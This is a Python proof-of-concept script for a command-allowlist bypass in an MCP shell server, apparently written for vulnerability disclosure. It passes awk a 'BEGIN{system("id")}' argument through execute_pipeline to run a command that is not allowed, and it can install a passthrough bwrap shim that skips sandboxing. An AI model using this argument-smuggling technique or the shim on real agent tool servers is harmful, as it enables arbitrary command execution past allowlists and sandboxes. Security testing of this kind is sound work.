#!/usr/bin/env python3
"""D3-012: model-context-shell command allowlist bypass via unvalidated args.

The server validates only the command name; `awk` is on the allowlist and its
`system()` runs a shell command. The PoC asserts on the output of `id` (visible
through the tool response even when bubblewrap is active).

Run:
    export POC_SOURCE=/path/to/model-context-shell   # commit f259d64
    python poc.py

If user namespaces are disabled on your host, the server needs a `bwrap` in
PATH that works. In the original test host we used a passthrough shim for that
reason: set POC_BWRAP_SHIM=1 to create and prepend one (see D3-012.md).
"""
import os
import stat
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client, text_of  # noqa: E402

PY = os.environ.get("POC_PYTHON", sys.executable)
SRC = Path(os.environ.get("POC_SOURCE", str(Path(__file__).resolve().parent / "src"))).resolve()

work = Path(tempfile.mkdtemp(prefix="d3-012-"))
env = {"TOOLHIVE_HOST": "127.0.0.1"}

if os.environ.get("POC_BWRAP_SHIM") == "1":
    shim = work / "shim"
    shim.mkdir()
    bwrap = shim / "bwrap"
    bwrap.write_text(
        '#!/bin/sh\n'
        'while [ $# -gt 0 ]; do\n'
        '  [ "$1" = "--" ] && shift && exec "$@"\n'
        '  shift\n'
        'done\n'
        'exit 1\n')
    bwrap.chmod(bwrap.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
    env["PATH"] = str(shim) + os.pathsep + os.environ.get("PATH", "")
    print(f"[shim] passthrough bwrap at {bwrap}")

print("[1/3] starting model-context-shell over stdio")
with Client([PY, str(SRC / "main.py"), "--transport", "stdio"],
            cwd=str(work), env=env, startup_timeout=90) as cli:
    print("tools:", ", ".join(t["name"] for t in cli.list_tools()))
    print("[2/3] calling execute_pipeline with awk system()")
    payload = {"pipeline": [{"type": "command", "command": "awk",
                             "args": ['BEGIN{system("id")}']}]}
    res = cli.call("execute_pipeline", payload, timeout=120)
    out = text_of(res)
    print("tool response:", out.strip()[:500])

print("[3/3] checking the output")
if "uid=" not in out:
    raise SystemExit("FAIL: 'id' output not found in the tool response")
print("PASS: awk's system() executed a non-allowlisted command (id)")

